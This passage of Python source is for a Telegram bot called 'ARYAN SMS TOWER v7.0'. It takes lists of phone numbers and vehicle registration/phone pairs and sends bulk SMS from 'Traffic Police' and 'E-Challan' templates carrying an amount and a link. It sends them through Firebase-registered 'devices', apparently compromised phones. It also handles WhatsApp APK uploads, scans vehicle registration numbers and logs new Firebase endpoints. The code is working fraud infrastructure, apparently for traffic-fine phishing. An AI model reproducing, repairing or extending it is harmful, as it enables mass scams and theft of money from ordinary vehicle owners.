    text = msg.text.strip()
    st = await state.get_state()
    is_admin = await DB.is_admin(uid)

    if not (await DB.get_setting("bot_on", "1")) == "1" and not is_admin:
        await msg.answer("🔴 Bot OFF.")
        return
    await DB.ensure_user(uid, msg.from_user.username or "")
    user = await DB.get_user(uid)
    if user["banned"]:
        await msg.answer("🚫 Banned.")
        return
    if not is_admin and not await check_join(bot, uid):
        await msg.answer(f"🔒 Join: {FORCE_CH_LINK}")
        return

    # Cancel
    if text == "❌ Cancel" or text == "/cancel":
        await state.clear()
        _PENDING_START.pop(uid, None)
        t = await cc_text(uid, is_admin)
        await msg.answer("Cancelled.\n\n" + t, reply_markup=kb_cc(is_admin),
                         parse_mode="HTML")
        return

    # ── FSM branches ───────────────────────────────────────
    if st == S.repeat_count:
        try:
            c = int(text)
            if not (1 <= c <= 50):
                raise ValueError
        except ValueError:
            await msg.answer("❌ Send number 1-50.")
            return
        data = await state.get_data()
        await state.clear()
        await after_repeat_count(bot, msg, uid, is_admin, c, data)
        return

    if st == S.upload_chat:
        await state.clear()
        nums = extract_numbers(text)
        if not nums:
            await msg.answer("❌ Koi valid number nahi mila.")
            return
        rows = [{"number": n, "phone": n, "NUMBER": n, "PHONE": n} for n in nums]
        did = await DB.save_data(uid, "chat_paste.txt", ["number"], rows)
        await msg.answer(
            box("DATA SAVED") + "\n"
            f"✅ <b>Extracted:</b> {len(nums):,}\n"
            f"📄 chat_paste.txt\n🆔 #{did}\n" + endbox(),
            parse_mode="HTML", reply_markup=kb_cc(is_admin))
        return

    if st == S.fb_chat:
        await state.clear()
        urls = extract_urls(text)
        if not urls:
            await msg.answer("❌ No URL found.")
            return
        await _process_fb_urls(msg, bot, uid, urls, is_admin)
        return

    if st == S.tpl_name:
        await state.update_data(tpl_name=text)
        await state.set_state(S.tpl_body)
        await msg.answer(
            box("NEW TEMPLATE — STEP 2/2") + "\n"
            f"📝 <b>{html.escape(text)}</b>\n\n"
            "Placeholders: <code>{VEHICLE}</code>, <code>{AMOUNT}</code>, <code>{NUMBER}</code>\n"
            + endbox(), reply_markup=kb_cancel(), parse_mode="HTML")
        return

    if st == S.tpl_body:
        data = await state.get_data()
        name = data.get("tpl_name", "unnamed")
        tid = await DB.save_template(uid, name, text)
        await state.clear()
        await msg.answer(
            box("TEMPLATE SAVED") + "\n"
            f"✅ <b>{html.escape(name)}</b>\n🆔 #{tid}\n✅ Active\n" + endbox(),
            parse_mode="HTML", reply_markup=kb_cc(is_admin))
        return

    if st == S.mp_data:
        await state.clear()
        rows, skips = parse_mp_pairs(text)
        if not rows:
            await msg.answer("❌ Format: <code>VEHICLE | PHONE</code>",
                             parse_mode="HTML")
            return
        await state.update_data(mp_rows=rows)
        sample = "\n".join(f"{i+1}. {r['VEHICLE']} → {r['number']}"
                           for i, r in enumerate(rows[:5]))
        skip_text = "\n\n❌ <b>Skipped:</b>\n" + "\n".join(f"• {s}" for s in skips[:5]) if skips else ""
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🚔 Traffic Police", callback_data="mp:tpl:police")],
            [InlineKeyboardButton(text="📋 E-Challan", callback_data="mp:tpl:echallan")],
            [InlineKeyboardButton(text="✏️ Custom", callback_data="mp:tpl:custom")],
            [InlineKeyboardButton(text="❌ Cancel", callback_data="cc:main")],
        ])
        await msg.answer(
            box("MPARIVAHAN PARSED") + "\n"
            f"✅ Valid: <b>{len(rows)}</b>\n❌ Skipped: {len(skips)}\n\n"
            f"📋 Sample:\n{sample}{skip_text}\n\n"
            "Template select karein.\n" + endbox(),
            parse_mode="HTML", reply_markup=kb)
        return

    if st == S.mp_amount:
        try:
            amt = int(text)
            if amt <= 0:
                raise ValueError
        except ValueError:
            await msg.answer("❌ Valid amount.")
            return
        await state.update_data(mp_amount=amt)
        await state.set_state(S.mp_link)
        await msg.answer(
            box("LINK INPUT") + "\n"
            f"💰 Amount: <b>{amt}</b>\n\n"
            "🔗 Link provide karein (https://...):\n" + endbox(),
            reply_markup=kb_cancel(), parse_mode="HTML")
        return

    if st == S.mp_template_body:
        await state.update_data(mp_tpl_name="Custom", mp_tpl_body=text)
        if "{LINK}" in text:
            await state.set_state(S.mp_link)
            await msg.answer(
                box("LINK INPUT") + "\n🔗 Link (https://...):\n" + endbox(),
                reply_markup=kb_cancel(), parse_mode="HTML")
        else:
            await state.update_data(mp_link="")
            await state.set_state(S.repeat_count)
            await msg.answer(
                box("SMS REPEAT COUNT") + "\n📨 Har number kitne SMS? (1-50)\n" + endbox(),
                reply_markup=kb_cancel(), parse_mode="HTML")
        return

    if st == S.mp_link:
        if not (text.startswith("http://") or text.startswith("https://")):
            await msg.answer("❌ Link http:// or https:// se start ho.")
            return
        await state.update_data(mp_link=text)
        await state.set_state(S.repeat_count)
        await msg.answer(
            box("SMS REPEAT COUNT") + "\n📨 Har number kitne SMS? (1-50)\n" + endbox(),
            reply_markup=kb_cancel(), parse_mode="HTML")
        return

    if st == S.schedule_time:
        if text.lower() == "cancel":
            await state.clear()
            await msg.answer("Cancelled.", reply_markup=kb_cc(is_admin))
            return
        ts = parse_ist_hhmm(text)
        if not ts:
            await msg.answer("❌ Format: 8:30 or 20:30")
            return
        data = await state.get_data()
        await state.clear()
        sid = await DB.add_schedule(
            uid, data.get("sched_filename", ""),
            data.get("sched_tpl_name", ""), data.get("sched_tpl_body", ""),
            data.get("sched_rows", []), data.get("sched_fb_urls", []),
            data.get("sched_count", 1), ts)
        await msg.answer(
            box("SCHEDULE SAVED") + "\n"
            f"🆔 #{sid}\n"
            f"⏰ {fmt_ist(ts)}\n"
            f"📊 {len(data.get('sched_rows', [])):,} × {data.get('sched_count', 1)}\n"
            + endbox(),
            parse_mode="HTML", reply_markup=kb_cc(is_admin))
        return

    # ── WhatsApp FSMs ──────────────────────────────────────
    if st == S.wa_apk:
        await msg.answer("📱 Send .apk file (as document).")
        return

    if st == S.wa_custom:
        await DB.update_user(uid, wa_custom_message=text)
        await state.clear()
        await msg.answer(
            box("✅ CUSTOM MESSAGE SAVED") + "\n"
            f"📝 {html.escape(text[:200])}\n" + endbox(),
            parse_mode="HTML", reply_markup=kb_cc(is_admin))
        return

    if st == S.wa_rc:
        rc_clean = re.sub(r'[\s\-]', '', text).upper()
        if not re.match(r'^[A-Z]{2}\d{2}[A-Z]{1,2}\d{3,}$', rc_clean):
            await msg.answer("❌ Format: <code>MH12AB1234</code>", parse_mode="HTML")
            return
        await state.update_data(wa_rc_start=rc_clean)
        await state.set_state(S.wa_count)
        await msg.answer(
            box("🔢 VEHICLE COUNT") + "\n"
            f"📍 Start: <code>{rc_clean}</code>\n"
            "Enter number (1-500):\n" + endbox(),
            reply_markup=kb_cancel(), parse_mode="HTML")
        return

    if st == S.wa_count:
        try:
            cnt = int(text)
            if not (1 <= cnt <= 500):
                raise ValueError
        except ValueError:
            await msg.answer("❌ Number 1-500.")
            return
        data = await state.get_data()
        rc_start = data.get("wa_rc_start")
        await state.clear()
        user = await DB.get_user(uid)
        if not user["wa_authenticated"]:
            await msg.answer("❌ Connect WhatsApp first.")
            return
        if user["wa_credits"] < cnt * WA_CREDITS_PER_SEND:
            await msg.answer(
                f"❌ Need {cnt * WA_CREDITS_PER_SEND} WA credits. "
                f"Balance: {user['wa_credits']}")
            return
        task_id = await DB.add_wa_task(uid, rc_start, cnt)
        status_msg = await msg.answer(
            box("✅ TASK CREATED") + "\n"
            f"🆔 <code>{task_id}</code>\n"
            f"📍 {rc_start} → +{cnt}\n"
            "⏳ Starting scan...\n" + endbox(),
            parse_mode="HTML")
        await WA._queue.put({
            "uid": uid, "task_id": task_id,
            "rc_start": rc_start, "count": cnt,
            "bot": bot, "status_msg": status_msg,
        })
        return

    if st == S.wa_bcast_msg:
        if not is_admin:
            await state.clear()
            return
        await state.clear()
        users = await DB.get_all_users()
        auth_users = [u for u in users if u["wa_authenticated"]]
        if not auth_users:
            await msg.answer("❌ No authenticated users.")
            return
        wait = await msg.answer(
            box("📲 WA BROADCAST-ALL") + "\n"
            f"📱 {len(auth_users)} authenticated users\n"
            "📤 Sending...\n" + endbox(), parse_mode="HTML")
        sent = failed = 0
        for u in auth_users:
            ok, _ = await WA.send_message(u["uid"], "self", text)
            # send to self via own number is not reliable
            # → fallback: mark as delivered through TG
            try:
                await bot.send_message(u["uid"],
                    f"📢 <b>Admin WA Broadcast</b>\n\n{text}",
                    parse_mode="HTML")
                sent += 1
            except Exception:
                failed += 1
            await asyncio.sleep(0.1)
        try:
            await wait.edit_text(
                box("✅ WA BCAST DONE") + "\n"
                f"✅ Sent: {sent}\n❌ Failed: {failed}\n" + endbox(),
                parse_mode="HTML")
        except TelegramBadRequest:
            pass
        return

    # ── Reply keyboard fallback ────────────────────────────
    if text in ("🏠 Main Menu", "Main Menu", "/menu", "/start"):
        await state.clear()
        t = await cc_text(uid, is_admin)
        await msg.answer(t, reply_markup=kb_cc(is_admin), parse_mode="HTML")
        await msg.answer("⌨️ Fallback:", reply_markup=kb_reply(is_admin))
        return
    if text in ("📥 Upload Data", "Upload Data"):
        await state.set_state(S.upload_file)
        await msg.answer(
            "Send CSV/TXT file OR paste numbers in chat. /cancel to exit.",
            reply_markup=kb_cancel())
        return
    if text in ("📝 Templates", "Templates"):
        tpls = await DB.list_templates(uid)
        active = await DB.get_active_template(uid)
        lines = [box("TEMPLATES")]
        if active:
            lines.append(f"✅ Active: <b>{html.escape(active['name'])}</b>")
        lines.append(f"📦 Saved: {len(tpls)}")
        for t in tpls[:10]:
            lines.append(f"#{t['id']} — {html.escape(t['name'])}")
        lines.append(endbox())
        await msg.answer("\n".join(lines), parse_mode="HTML")
        return
    if text in ("🔥 Firebase Hub", "Firebase Hub"):
        fbs = await DB.get_all_firebases() if is_admin else await DB.get_user_firebases(uid)
        lines = [box("FIREBASE HUB"), f"🔥 Total: {len(fbs):,}", ""]
        for fb in fbs[:10]:
            lines.append(f"<code>{html.escape(fb['url'][:60])}</code>")
        lines.append(endbox())
        await msg.answer("\n".join(lines), parse_mode="HTML")
        return
    if text.startswith("http") and "firebase" in text.lower():
        urls = extract_urls(text)
        if urls:
            await _process_fb_urls(msg, bot, uid, urls, is_admin)
            return
    if text in ("📊 Live Analytics", "Live Analytics"):
        fb_urls = await DB.get_unique_all_urls() if is_admin else \
                  [f["url"] for f in await DB.get_user_firebases(uid)]
        if not fb_urls:
            await msg.answer("📭 No firebases.")
            return
        wait = await msg.answer("📡 Scanning...")
        _, online = await scan_firebases(fb_urls)
        try:
            await wait.delete()
        except Exception:
            pass
        await msg.answer(
            box("LIVE ANALYTICS") + "\n"
            f"🔥 {len(fb_urls):,} · 📱 {online:,}\n"
            f"⚡ {online*CAPACITY_PER_DEVICE:,} capacity\n" + endbox(),
            parse_mode="HTML")
        return
    if text in ("🚀 Start Broadcast", "Start Broadcast"):
        await msg.answer("Use inline 🚀 button or /preflight.")
        return
    if text in ("⏸ Stop Broadcast", "Stop Broadcast"):
        job = JOBS.get(uid)
        if job and not job.get("done"):
            job["cancelled"] = True
            await msg.answer("⏸ Stop sent.")
        else:
            await msg.answer("ℹ️ No active job.")
        return
    if text in ("🕐 Schedule Send", "Schedule Send"):
        await msg.answer("Use inline 🕐 button.")
        return
    if text in ("🚗 MParivahan", "MParivahan"):
        await msg.answer("Format: <code>VEHICLE | PHONE</code>\nPaste data:",
                         parse_mode="HTML", reply_markup=kb_cancel())
        await state.set_state(S.mp_data)
        return
    if text in ("📲 WhatsApp", "WhatsApp"):
        user = await DB.get_user(uid)
        wa_auth = bool(user["wa_authenticated"])
        status_line = "🟢 Connected" if wa_auth else "🔴 Not Connected"
        try:
            await msg.answer(
                box("📲 WHATSAPP BROADCAST") + "\n"
                f"📱 {status_line}\n"
                f"💰 WA Credits: {user['wa_credits']}\n"
                f"📤 Sent: {user['wa_total_sent']}\n" + endbox(),
                parse_mode="HTML", reply_markup=kb_wa_main(wa_auth))
        except Exception:
            pass
        return
    if text in ("👥 Users", "Users") and is_admin:
        users = await DB.get_all_users()
        lines = [box("USERS"), f"👥 {len(users):,}", ""]
        for u in users[:25]:
            lines.append(f"<code>{u['uid']}</code> @{html.escape(u['username'] or '?')}")
        lines.append(endbox())
        await msg.answer("\n".join(lines), parse_mode="HTML")
        return
    if text in ("⚙️ Admin Settings", "Admin Settings") and is_admin:
        on = (await DB.get_setting("bot_on", "1")) == "1"
        await msg.answer(
            box("ADMIN SETTINGS") + "\n"
            f"🤖 {'🟢 ON' if on else '🔴 OFF'}\n"
            "/togglebot /addadmin /deladmin /ban /unban /gcast\n"
            "/wa_credits &lt;uid&gt; &lt;amt&gt;\n" + endbox(),
            parse_mode="HTML")
        return
    if text in ("🔀 Cross Broadcast", "Cross Broadcast") and is_admin:
        await state.update_data(
            bc_data_id=None, bc_tpl_id=None,
            bc_fb_urls=await DB.get_unique_all_urls(), bc_is_cross=True)
        await state.set_state(S.repeat_count)
        await msg.answer(
            box("CROSS BROADCAST") + "\n📨 Har number kitne SMS? (1-50)\n" + endbox(),
            reply_markup=kb_cancel(), parse_mode="HTML")
        return
    if text in ("🗺️ State Broadcast", "State Broadcast") and is_admin:
        await msg.answer("Use inline 🗺️ button.")
        return
    if text in ("📲 WA Monitor", "WA Monitor") and is_admin:
        users = await DB.get_all_users()
        auth_count = sum(1 for u in users if u["wa_authenticated"])
        await msg.answer(
            box("📲 WA MONITOR") + "\n"
            f"👥 Users: {len(users)}\n📱 Auth: {auth_count}\n"
            f"🟢 Contexts: {WA.active_count()}/{WA_MAX_CONTEXTS}\n" + endbox(),
            parse_mode="HTML")
        return
    if text in ("💬 WA Broadcast-All", "WA Broadcast-All") and is_admin:
        await state.set_state(S.wa_bcast_msg)
        await msg.answer(
            box("💬 WA BROADCAST-ALL") + "\n"
            "Send message to broadcast to all WA users.\n" + endbox(),
            parse_mode="HTML")
        return

    # ── Slash commands ─────────────────────────────────────
    if text.startswith("/addadmin"):
        if uid != OWNER_ID:
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /addadmin <uid>")
            return
        try:
            nid = int(parts[1])
            ok = await DB.add_admin(nid)
            await msg.answer(f"✅ Added: {nid}" if ok else "⚠️ Already admin.")
        except ValueError:
            await msg.answer("❌ Invalid.")
        return
    if text.startswith("/deladmin"):
        if uid != OWNER_ID:
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /deladmin <uid>")
            return
        try:
            nid = int(parts[1])
            ok = await DB.remove_admin(nid)
            await msg.answer(f"✅ Removed: {nid}" if ok else "⚠️ Cannot.")
        except ValueError:
            await msg.answer("❌ Invalid.")
        return
    if text.startswith("/ban"):
        if not is_admin:
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /ban <uid>")
            return
        try:
            bid = int(parts[1])
            if bid in HARD_ADMINS:
                await msg.answer("❌ Cannot ban admin.")
                return
            await DB.ensure_user(bid)
            await DB.update_user(bid, banned=1)
            await msg.answer(f"🚫 Banned: {bid}")
        except ValueError:
            await msg.answer("❌ Invalid.")
        return
    if text.startswith("/unban"):
        if not is_admin:
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /unban <uid>")
            return
        try:
            bid = int(parts[1])
            await DB.update_user(bid, banned=0)
            await msg.answer(f"✅ Unbanned: {bid}")
        except ValueError:
            await msg.answer("❌ Invalid.")
        return
    if text == "/togglebot":
        if not is_admin:
            return
        cur = (await DB.get_setting("bot_on", "1")) == "1"
        await DB.set_setting("bot_on", "0" if cur else "1")
        await msg.answer("✅ Toggled.")
        return
    if text.startswith("/gcast"):
        if not is_admin:
            return
        g = text[len("/gcast"):].strip()
        if not g:
            await msg.answer("Usage: /gcast <message>")
            return
        users = await DB.get_all_users()
        ok = fail = 0
        for u in users:
            try:
                await bot.send_message(u["uid"],
                    f"📢 <b>GLOBAL BROADCAST</b>\n\n{g}", parse_mode="HTML")
                ok += 1
            except Exception:
                fail += 1
            await asyncio.sleep(0.05)
        await msg.answer(f"✅ {ok} | ❌ {fail}")
        return
    if text.startswith("/wa_credits"):
        if not is_admin:
            return
        parts = text.split()
        if len(parts) < 3:
            await msg.answer("Usage: /wa_credits <uid> <amt>")
            return
        try:
            t_uid = int(parts[1])
            amt = int(parts[2])
            await DB.ensure_user(t_uid)
            await DB.add_wa_credits(t_uid, amt)
            await msg.answer(f"✅ Added {amt} WA credits to {t_uid}")
            try:
                await bot.send_message(t_uid,
                    f"💳 <b>WA Credits Added</b>\n+{amt} credits\n"
                    "Use 📲 WhatsApp to check balance.", parse_mode="HTML")
            except Exception:
                pass
        except ValueError:
            await msg.answer("❌ Invalid.")
        return
    if text.startswith("/wa_auth"):
        await cb_wa_auth.__wrapped__(msg, state, bot) if hasattr(cb_wa_auth, "__wrapped__") else None
        return

    # Help
    if text in ("/help", "❓ Help", "Help"):
        await msg.answer(
            box("❓ HELP") + "\n"
            "/start — Main menu\n"
            "/menu — Control Center\n"
            "/wa — WhatsApp Center\n"
            "/wa_auth — Connect WhatsApp (QR)\n"
            "/wa_apk — Upload APK\n"
            "/wa_scan — RC scan\n"
            "/wa_tasks — Your tasks\n"
            "/wa_stats — WA stats\n"
            "/wa_logout — Disconnect WA\n"
            "/wa_credits <uid> <amt> — Admin\n"
            "/preflight — Quick pre-flight\n"
            "/cancel — Cancel state\n" + endbox(),
            parse_mode="HTML")
        return

    await msg.answer("🤔 Samajh nahi aaya. /start ya /help")


# ══════════════════════════════════════════════════════════════
#  FIREBASE URL PROCESSOR
# ══════════════════════════════════════════════════════════════
async def _process_fb_urls(msg: Message, bot: Bot, uid: int,
                           urls: list[str], is_admin: bool):
    wait = await msg.answer(f"🔄 Checking {len(urls)} URL(s)...")
    existing = {fb["url"] for fb in await DB.get_user_firebases(uid)}
    valid, invalid = [], []
    for url in urls:
        if url in existing:
            invalid.append(url)
            continue
        clients = await FB.get_clients(url)
        if not clients:
            invalid.append(url)
            continue
        await DB.add_firebase(uid, url)
        online = sum(1 for v in clients.values() if dev_online(v))
        valid.append((url, online, len(clients)))
        if await DB.fb_log_mark(url):
            try:
                await bot.send_message(FB_LOG_CH,
                    f"{em('fire')} <b>NEW FIREBASE</b>\n\n"
                    f"🔗 {url}\n📱 Clients: {len(clients)}\n"
                    f"👤 @{msg.from_user.username or uid}\n🕐 {ist_now()} IST",
                    parse_mode="HTML")
            except Exception:
                pass
    try:
        await wait.delete()
    except Exception:
        pass
    if valid:
        lines = [f"✅ <code>{html.escape(u)}</code>\n   📱 {on}/{tot} online"
                 for u, on, tot in valid]
        await msg.answer(
            box("FIREBASES ADDED") + "\n"
            f"🔥 Added: <b>{len(valid)}</b>\n"
            f"❌ Skipped: <b>{len(invalid)}</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines) + "\n" + endbox(),
            parse_mode="HTML", reply_markup=kb_cc(is_admin))
    else:
        await msg.answer(f"❌ No valid Firebase. Skipped: {len(invalid)}",
                         reply_markup=kb_cc(is_admin))


# ══════════════════════════════════════════════════════════════
#  DOCUMENT HANDLER
# ══════════════════════════════════════════════════════════════
@R.message(F.document)
async def handle_file(msg: Message, state: FSMContext, bot: Bot):
    uid = msg.from_user.id
    st = await state.get_state()
    is_admin = await DB.is_admin(uid)

    # WA APK upload
    if st == S.wa_apk:
        if not msg.document.file_name.lower().endswith(".apk"):
            await msg.answer("❌ Send .apk file.")
            return
        try:
            file_id = msg.document.file_id
            os.makedirs(WA_APK_DIR, exist_ok=True)
            f = await bot.get_file(file_id)
            path = os.path.join(WA_APK_DIR, f"{uid}_{file_id}.apk")
            await bot.download_file(f.file_path, path)
            await DB.update_user(uid, wa_apk_file_id=file_id)
            await state.clear()
            size_mb = msg.document.file_size / (1024 * 1024)
            await msg.answer(
                box("✅ APK UPLOADED") + "\n"
                f"📱 {html.escape(msg.document.file_name)}\n"
                f"📦 {size_mb:.2f} MB\n" + endbox(),
                parse_mode="HTML", reply_markup=kb_wa_main(True))
        except Exception as e:
            await msg.answer(f"❌ APK download failed: {e}")
        return

    if st not in (S.upload_file, S.fb_file, S.mp_data):
        await msg.answer("📁 File upload active nahi hai.",
                         reply_markup=kb_cc(is_admin))
        return

    try:
        f = await bot.get_file(msg.document.file_id)
        content = (await bot.download_file(f.file_path)).decode("utf-8", errors="ignore")
    except Exception as ex:
        await msg.answer(f"❌ Download failed: {ex}")
        return
    filename = msg.document.file_name or "upload.txt"

    if st == S.fb_file:
        await state.clear()
        urls = extract_urls(content)
        if not urls:
            await msg.answer("❌ No URL in file.")
            return
        await _process_fb_urls(msg, bot, uid, urls, is_admin)
        return

    if st == S.mp_data:
        await state.clear()
        rows, skips = parse_mp_pairs(content)
        if not rows:
            await msg.answer("❌ No valid pairs in file.")
            return
        await state.update_data(mp_rows=rows)
        sample = "\n".join(f"{i+1}. {r['VEHICLE']} → {r['number']}"
                           for i, r in enumerate(rows[:5]))
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🚔 Traffic Police", callback_data="mp:tpl:police")],
            [InlineKeyboardButton(text="📋 E-Challan", callback_data="mp:tpl:echallan")],
            [InlineKeyboardButton(text="✏️ Custom", callback_data="mp:tpl:custom")],
            [InlineKeyboardButton(text="❌ Cancel", callback_data="cc:main")],
        ])
        await msg.answer(
            box("MPARIVAHAN PARSED") + "\n"
            f"📄 {html.escape(filename)}\n"
            f"✅ Valid: {len(rows)}\n❌ Skipped: {len(skips)}\n\n"
            f"📋 Sample:\n{sample}\n" + endbox(),
            parse_mode="HTML", reply_markup=kb)
        return

    # upload_file
    await state.clear()
    wait = await msg.answer(f"📄 Parsing {html.escape(filename)}...")
    columns, rows, skips = parse_upload(filename, content)
    try:
        await wait.delete()
    except Exception:
        pass
    if not rows:
        await msg.answer("❌ No valid numbers in file.")
        return
    did = await DB.save_data(uid, filename, columns, rows)
    cols = ", ".join(columns[:8])
    await msg.answer(
        box("DATA UPLOADED") + "\n"
        f"📄 {html.escape(filename)}\n"
        f"🔢 Rows: {len(rows):,}\n"
        f"📊 Columns: {html.escape(cols)}\n"
        f"🆔 #{did}\n"
        + (f"❌ Skipped: {len(skips)}\n" if skips else "") + endbox(),
        parse_mode="HTML", reply_markup=kb_cc(is_admin))


@R.callback_query(F.data == "noop")
async def cb_noop(cq: CallbackQuery):
    await cq.answer()


# ══════════════════════════════════════════════════════════════
#  HEALTH SERVER (Render)
# ══════════════════════════════════════════════════════════════
async def health_server():
    if not HAS_WEB:
        log.warning("aiohttp web not available, skipping health server")
        return

    async def health(request):
        return web.Response(text="ok")

    async def root(request):
        return web.Response(text="ARYAN SMS TOWER v7.0 running")

    app = web.Application()
    app.router.add_get("/", root)
    app.router.add_get("/healthz", health)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    log.info(f"🌐 Health server on 0.0.0.0:{PORT}")


# ══════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════
async def main():
    global DB
    DB = Store(DB_PATH)
    await DB.connect()
    log.info(f"💾 DB: {DB_PATH}")

    if HAS_PLAYWRIGHT:
        try:
            await WA.init()
            log.info("✅ WhatsApp manager initialized")
        except Exception as e:
            log.warning(f"WA init failed: {e}")

    bot = Bot(token=BOT_TOKEN)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)
    me = await bot.get_me()
    log.info(f"✅ @{me.username} — ARYAN SMS TOWER v7.0")

    await bot.delete_webhook(drop_pending_updates=True)
    asyncio.create_task(schedule_worker(bot))
    if HAS_WEB:
        asyncio.create_task(health_server())

    try:
        await bot.send_message(OWNER_ID,
            f"{em('fire')} <b>ARYAN SMS TOWER v7.0 ONLINE</b>\n"
            f"@{me.username}\n"
            f"{em('bolt')} SMS + MParivahan + WhatsApp\n"
            f"{em('rocket')} Render ready",
            parse_mode="HTML")
    except Exception:
        pass

    try:
        await dp.start_polling(bot)
    finally:
        await WA.close()
        await FB.close()
        await DB.close()


if __name__ == "__main__":
    try:
        import uvloop
        uvloop.install()
    except ImportError:
        pass
    asyncio.run(main())